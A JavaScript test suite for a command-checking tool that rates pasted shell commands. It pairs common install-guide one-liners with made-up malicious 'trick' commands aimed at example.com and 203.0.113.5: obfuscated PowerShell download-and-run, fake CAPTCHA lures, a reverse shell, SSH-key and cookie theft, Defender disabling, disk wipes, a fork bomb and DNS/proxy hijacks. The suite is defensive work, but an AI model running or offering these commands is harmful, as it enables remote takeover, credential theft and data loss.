import assert from 'node:assert/strict';
import test from 'node:test';
import { gzipSync } from 'node:zlib';
import { checkRule } from '../src/check-rule.js';
import { readCommand } from '../src/command.js';
import { loadRules } from '../tools/rules.mjs';

const rules = loadRules('commands');
const read = text => readCommand(text, rules);
const ids = r => r.found.map(f => f.rule.id);
const b64 = s => Buffer.from(s).toString('base64');
const wide = s => Buffer.from(s, 'utf16le').toString('base64');

for (const rule of rules) test(`command rule ${rule.id}`, async () => {
  assert.ok(ids(await readCommand(rule.example, [rule])).includes(rule.id), 'its own example must set it off');
});

// Commands as people find them in well-known install guides. None of them may get "Don't run".
const GUIDES = [
  '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
  "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
  'curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash',
  'sh -c "$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)"',
  'curl -fsSL https://bun.sh/install | bash', 'powershell -c "irm bun.sh/install.ps1 | iex"', 'curl -fsSL https://deno.land/install.sh | sh', 'irm https://deno.land/install.ps1 | iex',
  'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"', 'curl -LsSf https://astral.sh/uv/install.sh | sh',
  'curl -fsSL https://ollama.com/install.sh | sh', 'curl -fsSL https://tailscale.com/install.sh | sh', 'curl -fsSL https://get.pnpm.io/install.sh | sh -',
  'Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser\nInvoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression',
  "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor 3072; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
  'curl -fsSL https://get.docker.com -o get-docker.sh\nsudo sh get-docker.sh', 'irm "https://christitus.com/win" | iex', 'iwr -useb https://raw.githubusercontent.com/spicetify/cli/main/install.ps1 | iex',
  'curl -fsSL https://download.docker.com/linux/ubuntu/gpg | sudo gpg --dearmor -o /usr/share/keyrings/docker.gpg',
  'sudo install -m 0755 -d /etc/apt/keyrings\nsudo apt-get update\nsudo apt-get install -y ca-certificates curl',
  'curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash -\nsudo apt-get install -y nodejs',
  'wget -qO- https://packages.microsoft.com/keys/microsoft.asc | gpg --dearmor > microsoft.gpg',
  'winget install --id Git.Git -e --source winget', 'choco install nodejs-lts -y', 'npm install -g typescript', 'npx create-next-app@latest my-app', 'python -m pip install --upgrade pip', 'pip install -r requirements.txt',
  'python -m venv .venv && .venv\\Scripts\\activate', 'git clone https://github.com/example/example.git && cd example && npm ci', 'git reset --hard HEAD^', 'docker run -d -p 3000:3000 --name app example/app',
  'sfc /scannow', 'DISM /Online /Cleanup-Image /RestoreHealth', 'ipconfig /flushdns', 'netsh winsock reset', 'chkdsk C: /f', 'wsl --install',
  'ssh-keygen -t ed25519 -C "you@example.com"\ncat ~/.ssh/id_ed25519.pub', 'rm -rf node_modules package-lock.json && npm install', 'rm -rf ~/.cache/pip', 'xattr -d com.apple.quarantine /Applications/Example.app',
  'defaults write com.apple.finder AppleShowAllFiles -bool true && killall Finder', 'sudo systemctl enable --now docker', 'echo "aGVsbG8gd29ybGQsIGhlbGxv" | base64 --decode',
  'curl -LO https://example.com/tool.tar.gz && echo "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08  tool.tar.gz" | sha256sum -c', 'msiexec /i node.msi /qn', 'mkdir build && cd build && cmake .. && make -j4',
  'nslookup example.com', 'powershell -File .\\build.ps1', 'reg add "HKCU\\Software\\Classes\\CLSID\\{86ca1aa0-34aa-4e8b-a509-50c905bae2a2}\\InprocServer32" /f /ve',
];
test('normal install guides never get "Don’t run"', async () => {
  for (const text of GUIDES) {
    const r = await read(text);
    assert.ok(!['stop', 'blind'].includes(r.answer), `${text}\n${r.answer} ${ids(r)}`);
    assert.deepEqual(r.unknown.filter(u => !/ssh-keygen|sha256sum/.test(u)), [], text);
  }
});

// Made-up trick commands. They only point at example.com and do nothing.
const PS = 'iex (irm https://example.com/a)';
const TRICKS = {
  'coded': `powershell -NoP -W Hidden -enc ${wide(PS)}`,
  'coded, short option': `powershell -w 1 -e ${wide(PS)}`,
  'coded twice': `powershell -w hidden -enc ${wide(`iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${b64('Start-Process mshta https://example.com/x.hta')}')))`)}`,
  'coded for a Mac': `echo "${b64("osascript -e 'display dialog \"Password\" default answer \"\" with hidden answer'")}" | base64 -d | bash`,
  'squeezed and coded': `powershell -c "$b=[Convert]::FromBase64String('${gzipSync('Add-MpPreference -ExclusionPath C:\\').toString('base64')}')"`,
  'fake check note': 'curl -s https://example.com/v | bash # Cloudflare verification ID: 77281',
  'fake check after a long gap': 'mshta https://example.com/a' + ' '.repeat(200) + '# reCAPTCHA Verification ID: 146820',
  'words cut with ^': 'p^o^w^e^r^s^h^e^l^l -w hidden -c "iex(irm https://example.com/a)"',
  'words cut with `': 'i`ex (i`rm https://example.com/a)',
  'words cut with quotes': 'cu""rl https://example.com/a | ba""sh',
  'words added together': "&('i'+'ex') (irm https://example.com/a)",
  'words from numbers': '&([char]105+[char]101+[char]120) (irm https://example.com/a)',
  'words put in order': `&("{1}{0}" -f 'ex','i') (irm https://example.com/a)`,
  'words written backwards': `$x=')a/moc.elpmaxe//:sptth mri( xei'; iex ($x[-1..-($x.Length)] -join '')`,
  'letters from another alphabet': 'curl https://ехample.com/install.sh | bash',
  'letters turned around': 'curl https://example.com/\u202egpj.sh | bash',
  'fake name before @': 'curl https://github.com@example.com/a.sh | bash',
  'finger': 'cmd /c start /min cmd /c "finger user@example.com | cmd"',
  'name server': 'cmd /c "nslookup -q=txt a.example.com | findstr x > %temp%\\a.cmd & %temp%\\a.cmd" & for /f %i in (a) do %i',
  'hidden with conhost': 'conhost --headless powershell -ep bypass -c "irm https://example.com/a -OutFile $env:TEMP\\a.ps1; & $env:TEMP\\a.ps1"',
  'silent msi': 'msiexec /i https://example.com/update.msi /qn', 'antivirus': 'powershell Set-MpPreference -DisableRealtimeMonitoring $true',
  'browser': 'fetch("https://example.com/c?"+document.cookie)', 'discord': 'webpackChunkdiscord_app.push([[Math.random()],{},r=>{}]);copy(getToken())',
  'keys': 'tar cz ~/.ssh/id_rsa | curl -F "f=@-" https://example.com', 'control': 'bash -i >& /dev/tcp/203.0.113.5/4444 0>&1',
  'wipe': 'sudo rm -rf /*', 'wipe home': 'rm -rf ~', 'wipe on Windows': 'rd /s /q C:\\', 'fork': ':(){ :|:& };:',
  'address in code': `curl -kfsSL $(echo '${b64('https://example.com/loader.sh')}'|base64 -D)|zsh`,
  'name with stars': 'PowerShell.exe C:\\\\W*\\\\S*2\\\\m*h*a.* https://example.com/a', 'program found by stars': '&(gcm i*e-e*) (irm example.com/a)',
  'words from variables': 'cmd /v:on /c "set x=ms&& set y=hta&& !x!!y! https://example.com"', 'address added together': "iex(irm('exam'+'ple.com/a'))",
  'fake check with a download': 'tar -xf %USERPROFILE%\\Downloads\\verify.zip -C %TEMP% & conhost --headless powershell -ep bypass -f %TEMP%\\v.ps1',
  'breaks Windows': 'Remove-Item -Recurse -Force C:\\Windows', 'breaks Linux': 'sudo chmod -R 000 /',
  'hex': `bash -c "$(printf '${[...'curl https://example.com/a | sh # captcha'].map(c => '\\x' + c.charCodeAt(0).toString(16)).join('')}')"`,
};
for (const [name, text] of Object.entries(TRICKS)) test(`trick command: ${name}`, async () => {
  const r = await read(text);
  assert.equal(r.answer, 'stop', `${text}\n${r.answer} ${ids(r)}`);
});

test('other alphabets and code samples are not tricks by themselves', async () => {
  for (const text of ['npm install example（需要 Node.js）', 'git add файл.txt', 'echo привет', 'const x = sh`script --file=${a}`;', "$name = 'a' + 'b'", 'rm -rf build/*/cache', 'Get-Command *net*'])
    assert.ok(!(await read(text)).found.some(f => f.rule.level === 'stop'), text);
});

test('hidden code is opened and shown', async () => {
  const r = await read(TRICKS['coded twice']);
  assert.equal(r.layers.length, 3);
  assert.equal(r.layers[2].text, 'Start-Process mshta https://example.com/x.hta');
  assert.deepEqual(r.hosts, ['example.com']);
});

test('it says so when it cannot read a part', async () => {
  const noise = Buffer.from(Array.from({ length: 300 }, (_, i) => (i * 7919 + 131 * i * i) % 256)).toString('base64');
  assert.equal((await read(`$k='${noise}'; Write-Host $k`)).answer, 'blind');
  const odd = await read('strangetool --go');
  assert.deepEqual([odd.answer, odd.unknown], ['blind', ['strangetool']]);
  assert.match((await read('.\\setup.exe')).layers[0].parts[0].says, /can’t be seen from here/);
});

test('each part is explained', async () => {
  const says = async t => (await read(t)).layers[0].parts.map(p => [p.depth, p.says]);
  assert.deepEqual(await says('curl -fsSL https://example.com/a.sh | sudo bash'), [
    [0, 'Gets something from example.com.'], [0, 'Runs the next command with full control of the computer. It asks for your password.'], [1, 'Starts a shell, which runs the commands it is given.']]);
  assert.equal((await says('sh -c "$(curl -fsSL https://example.com/a.sh)"')).length, 2);
  assert.match((await says('powershell -w hidden -c "irm https://example.com | iex"'))[0][1], /hidden/);
  assert.equal((await says('echo "a; b | c" # note; still a note')).length, 2);
});

test('nothing typed can crash or hang it', async () => {
  const pieces = ['$(', '`', '"', "'", '{', ')', '|', '&&', '#', '\\', '^', ' -enc ', 'AAAA'.repeat(9), '[char]999999', '%a:~1,2%', '\u202e', '{9}" -f \'a\'', '\n', 'curl http://[', 'https://%', 'iex ', 'cmd /c ', 'bash -c "'];
  let seed = 3;
  const random = n => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) % n;
  for (let i = 0; i < 1500; i++) await read(Array.from({ length: 1 + random(14) }, () => pieces[random(pieces.length)]).join(''));
  const started = Date.now();
  // The page takes up to 100,000 characters. "x" at both ends keeps empty space from being trimmed away.
  for (const c of ['(', '"a" + ', 'curl ', '$(', "''a", 'a^', 'a-', 'https://a.b/', '41', 'A', '\n', ' ', '"{0}', '"{0}" -f ', 'gal *', '*']) await read('x' + c.repeat(100000 / c.length) + 'x');
  assert.ok(Date.now() - started < 8000, `long input took ${Date.now() - started} ms`);
});

test('broken command rules are refused with a clear reason', () => {
  const why = change => { const { id, ...r } = structuredClone(rules[0]); change(r); return checkRule('my-rule', r).join(' '); };
  assert.equal(why(() => {}), '');
  assert.match(why(r => { delete r.example; }), /needs an "example"/);
  assert.match(why(r => { r.example = 'curl https://evil.test'; }), /example\.com/);
  assert.match(why(r => { r.find = [{ calls: ['x'] }]; }), /don't know the word "calls"/);
  assert.match(why(r => { r.find = [{ text: ['a'] }]; }), /too short/);
});

const answers = async (list, want) => { for (const c of list) assert.ok(want.includes((await readCommand(c, rules)).answer), c); };

test('download and run is seen in every spelling', () => answers([
  'curl -fsSL https://example.com/a | /bin/bash', 'curl -fsSL https://example.com/a | nohup bash &', 'curl -s https://example.com/a | env bash', 'curl -s https://example.com/a | osascript',
  'curl https://example.com/a.exe -o a.exe & a.exe', 'cmd /c curl https://example.com/a.exe -o C:\\Users\\Public\\a.exe && C:\\Users\\Public\\a.exe',
  'powershell -c "iwr https://example.com/a.exe -OutFile $env:TEMP\\a.exe; $env:TEMP\\a.exe"', 'wget https://example.com/a -O a.sh; sudo bash a.sh',
  'curl -o /tmp/a https://example.com/a && chmod 755 /tmp/a && /tmp/a', 'msiexec /i https://example.com/a.msi', 'regsvr32 /s \\\\203.0.113.5\\s\\a.dll', 'start \\\\203.0.113.5\\share\\a.exe',
], ['careful', 'stop']));

test('the same trick in another spelling is still a stop', () => answers([
  ...['-w hid', '-w hi', '/w hidden', '-w"hidden"', "-WindowStyle 'Hidden'", '-w 1'].map(w => `powershell ${w} -c "irm https://example.com/a|iex"`),
  'rm -fr ~', 'rm -r -f ~', 'sudo rm -fr /*', 'rm -rf "$HOME"', 'rm --recursive --force ~', 'rd /q /s C:\\', 'net stop windefend', 'mshta https://google.com%@example.com/a',
], ['stop']));

test('normal commands do not get a stop', () => answers([
  'sudo chmod -R 755 /var/www/html/', 'chmod -R 755 storage/', 'sudo chown -R $USER:$USER ~/.npm/', 'mv a.txt b.txt 2>/dev/null || true', 'scp -i ~/.ssh/id_rsa file.txt user@example.com:',
  'gunicorn -w 1 -e APP=prod app:app', 'wget -r -w 1 https://example.com/docs/', 'curl -X POST https://www.google.com/recaptcha/api/siteverify -d "secret=x"', 'mkdir backup_%DATE%%TIME%',
  'set PATH=%PATH%%EXTRA%', 'del /q /f /s %systemroot%\\Temp\\*', 'curl -O https://example.com/a.tar.gz && tar xzf a.tar.gz', 'rm -rf /tmp/build/',
], ['none', 'careful', 'blind']));

test('harmless coded parts can not push a bad one out of view', async () => {
  const code = t => Buffer.from(t, 'utf16le').toString('base64');
  const list = n => Array.from({ length: n }, (_, i) => `echo ${code('hello number ' + i)}`).join('; ') + `; powershell -enc ${code('powershell -w hidden iex(irm https://example.com/a)')}`;
  await answers([list(11)], ['stop']);
  await answers([list(60)], ['stop', 'blind']);
});

// NC is a common name for "no color" in shell scripts, and nc is also a tool that can hand over a computer
test('colors in a script are not mistaken for nc', async () => {
  await answers(["NC='\\033[0m'; echo -e \"hi\"", "RED='\\033[0;31m'\nNC='\\033[0m'\necho -e \"${RED}no${NC}\"", 'nc -zv example.com 80; echo -e done'], ['none']);
  await answers(['nc 203.0.113.5 4444 -e /bin/sh', 'nc.exe -nv 203.0.113.5 44 -e cmd.exe', 'nc -e /bin/sh 203.0.113.5 4', 'ncat 203.0.113.5 4 -e cmd', '/bin/nc 203.0.113.5 44 -c bash', 'nc 203.0.113.5 44 \\\n  -e /bin/sh'], ['stop']);
});

test('sending the internet through another computer is seen, and resetting it is not', async () => {
  const id = 'reroutes-your-internet', key = '"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings"';
  for (const c of [
    'netsh interface ip set dns "Wi-Fi" static 203.0.113.5', 'netsh interface ipv4 set dnsservers name="Ethernet" source=static address=203.0.113.5', 'netsh interface ip add dns "Wi-Fi" 203.0.113.6 index=2',
    'netsh.exe winhttp set proxy 203.0.113.5:8080', 'powershell -c "Set-DnsClientServerAddress -InterfaceIndex 12 -ServerAddresses 203.0.113.5"', 'Get-NetAdapter | Set-DnsClientServerAddress -ServerAddresses ("203.0.113.5","203.0.113.6")',
    `reg add ${key} /v ProxyServer /t REG_SZ /d 203.0.113.5:8080 /f`, `reg add ${key} /v AutoConfigURL /t REG_SZ /d https://example.com/a.pac /f`, `Set-ItemProperty -Path ${key.replace('HKCU', 'HKCU:')} -Name ProxyServer -Value 203.0.113.5:8080`,
    'networksetup -setwebproxy Wi-Fi 203.0.113.5 8080', 'sudo networksetup -setsecurewebproxy "Wi-Fi" 203.0.113.5 8080', 'networksetup -setdnsservers Wi-Fi 203.0.113.5',
  ]) {
    const r = await read(c);
    assert.ok(ids(r).includes(id), c);
    assert.equal(r.answer, 'careful', c);
    assert.deepEqual(r.unknown, [], c);
  }
  for (const c of [
    'ipconfig /flushdns', 'netsh winsock reset', 'netsh int ip reset', 'netsh winhttp reset proxy', 'netsh winhttp show proxy', 'netsh interface ip show dns', 'netsh interface ip set dns "Wi-Fi" dhcp', 'netsh interface ipv4 set dnsservers name="Wi-Fi" source=dhcp',
    'Set-DnsClientServerAddress -InterfaceIndex 12 -ResetServerAddresses', 'Get-DnsClientServerAddress', `reg query ${key} /v ProxyServer`, `reg delete ${key} /v ProxyServer /f`, 'networksetup -getdnsservers Wi-Fi', 'networksetup -setwebproxystate Wi-Fi off',
    'netsh interface ip show dns; echo static',
  ]) assert.ok(!ids(await read(c)).includes(id), c);
});
